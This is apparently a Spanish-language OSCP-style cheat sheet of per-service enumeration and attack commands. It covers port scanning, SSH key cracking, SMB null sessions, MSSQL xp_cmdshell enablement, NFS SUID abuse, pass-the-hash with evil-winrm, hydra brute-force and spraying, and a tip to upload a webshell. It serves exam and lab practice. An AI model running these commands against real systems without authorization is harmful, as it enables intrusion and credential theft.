# Comandos — Enumeración por servicio

> Variables: `$IP`, `$RANGE`, `$DOMAIN`, `$LHOST`. Guarda hallazgos en `scans/` y credenciales en `loot/creds.txt`.

## Nmap — base

```bash
# Todos los puertos TCP
nmap -p- --open -sS --min-rate 5000 -n -Pn $IP -oN scans/allports.txt
# Versión + scripts + SO sobre los abiertos
nmap -p$ports -sVC -O $IP -oN scans/detailed.txt
# UDP
sudo nmap -sU --top-ports 100 $IP -oN scans/udp.txt
# Scripts de vuln (NSE — permitido en examen)
nmap -p$ports --script vuln $IP -oN scans/vuln.txt
```

| Flag | Qué hace | | Flag | Qué hace |
|------|----------|---|------|----------|
| `-sS` | SYN (stealth) | | `-sC` | scripts default |
| `-sT` | connect (sin root / a través de proxychains) | | `-sV` | versión |
| `-sU` | UDP | | `-Pn` | sin ping |
| `-p-` | todos los puertos | | `-oA` | todos los formatos |

---

## FTP (21)

```bash
nmap --script ftp-anon,ftp-syst -p21 $IP
ftp $IP                     # prueba anonymous:anonymous
# dentro: binary ; ls -la ; get <fichero> ; put <fichero> (¿escritura?)
wget -r ftp://anonymous:anonymous@$IP/
```
- Si FTP escribe en el **webroot** → sube una webshell y ejecútala por HTTP.

## SSH (22)

```bash
nmap --script ssh2-enum-algos,ssh-auth-methods -p22 $IP
ssh-audit $IP
ssh <user>@$IP
# Clave privada encontrada:
chmod 600 id_rsa; ssh -i id_rsa <user>@$IP
ssh2john id_rsa > hash; john --wordlist=/usr/share/wordlists/rockyou.txt hash
```

## SMTP / POP3 / IMAP (25 / 110 / 143)

```bash
nmap --script smtp-commands,smtp-enum-users -p25 $IP
smtp-user-enum -M RCPT -U users.txt -D $DOMAIN -t $IP
# Manual
nc -nv $IP 25         # HELO x / VRFY root / EXPN
```

## DNS (53)

```bash
dig axfr $DOMAIN @$IP               # zone transfer
dnsrecon -d $DOMAIN -n $IP -t axfr
# Fuzzing de subdominios/vhosts (web):
ffuf -u http://$IP/ -H "Host: FUZZ.$DOMAIN" -w subdomains.txt -fs <tam_baseline>
```

## HTTP/HTTPS (80 / 443 / 8080) → ver también [02-Web.md](02-Web.md)

```bash
whatweb http://$IP
curl -sI http://$IP ; curl -s http://$IP/robots.txt
nikto -h http://$IP -o scans/nikto.txt          # permitido en examen
# Fuzzing de directorios + ficheros CON extensiones (clave en OSCP)
feroxbuster -u http://$IP -w /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt -x php,txt,html
gobuster dir -u http://$IP -w /usr/share/wordlists/dirb/common.txt -x php,txt,html,asp,aspx -b 403,404
ffuf -u http://$IP/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-files.txt -e .php,.txt
```
- Mira **código fuente**, comentarios, archivos `.js`, `.git/`, `backup`, paneles de login, versión del CMS.

## SMB / NetBIOS (139 / 445) — muy rentable

```bash
nmap -p445 --script "smb-enum-shares,smb-enum-users,smb-os-discovery,smb-security-mode,smb-vuln-*" $IP
# Sesión nula / anónima
smbclient -N -L //$IP/
smbmap -H $IP -u '' -p ''
smbmap -H $IP -u guest -p ''
# Con credenciales
smbclient -L //$IP/ -U '<user>%<pass>'
smbmap -H $IP -u <user> -p <pass>
smbclient //$IP/<share> -U '<user>%<pass>'      # get/put dentro
# netexec (crackmapexec)
nxc smb $IP -u <user> -p <pass> --shares
nxc smb $IP -u <user> -p <pass> --users
nxc smb $IP -u <user> -p <pass> -M spider_plus
```
- Versión antigua → `smb-vuln-ms17-010` (EternalBlue). Lee el exploit manual antes de lanzarlo.

## SNMP (161/udp)

```bash
nmap -sU -p161 --script snmp-info $IP
snmpwalk -v2c -c public $IP
snmpwalk -v2c -c public $IP 1.3.6.1.4.1.77.1.2.25   # usuarios
onesixtyone -c /usr/share/seclists/Discovery/SNMP/common-snmp-community-strings.txt $IP
snmp-check $IP -c public
```

## MySQL (3306) / MSSQL (1433)

```bash
# MySQL
mysql -h $IP -u root -p
nmap -p3306 --script mysql-empty-password,mysql-info $IP
# MSSQL (sa / credenciales)
nmap -p1433 --script ms-sql-info,ms-sql-ntlm-info,ms-sql-empty-password $IP
impacket-mssqlclient <user>:<pass>@$IP -windows-auth
# Dentro de MSSQL: habilitar xp_cmdshell
EXEC sp_configure 'show advanced options',1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;
EXEC xp_cmdshell 'whoami';
```

## NFS (2049)

```bash
showmount -e $IP
mkdir /mnt/nfs && sudo mount -t nfs $IP:/<share> /mnt/nfs -o nolock
# no_root_squash → crea binario SUID como root local y ejecútalo en la víctima
```

## RDP (3389)

```bash
nmap -p3389 --script rdp-ntlm-info $IP
xfreerdp /u:<user> /p:<pass> /v:$IP /cert:ignore +clipboard /dynamic-resolution
nxc rdp $IP -u <user> -p <pass>
```

## WinRM (5985 / 5986)

```bash
nxc winrm $IP -u <user> -p <pass>
evil-winrm -i $IP -u <user> -p '<pass>'
evil-winrm -i $IP -u <user> -H <nthash>     # pass-the-hash
```

---

## Fuerza bruta dirigida (cuando hay usuario válido)

```bash
# SSH / FTP / SMB
hydra -l <user> -P /usr/share/wordlists/rockyou.txt $IP ssh
hydra -L users.txt -P pass.txt $IP ftp
nxc smb $IP -u users.txt -p pass.txt           # spraying
# Formulario web (POST)
hydra -l admin -P rockyou.txt $IP http-post-form "/login.php:user=^USER^&pass=^PASS^:F=incorrect"
```
> Úsalo con cabeza: en OSCP es más habitual encontrar credenciales que reventar rockyou entero. No lo lances contra SSH a lo bruto sin motivo.
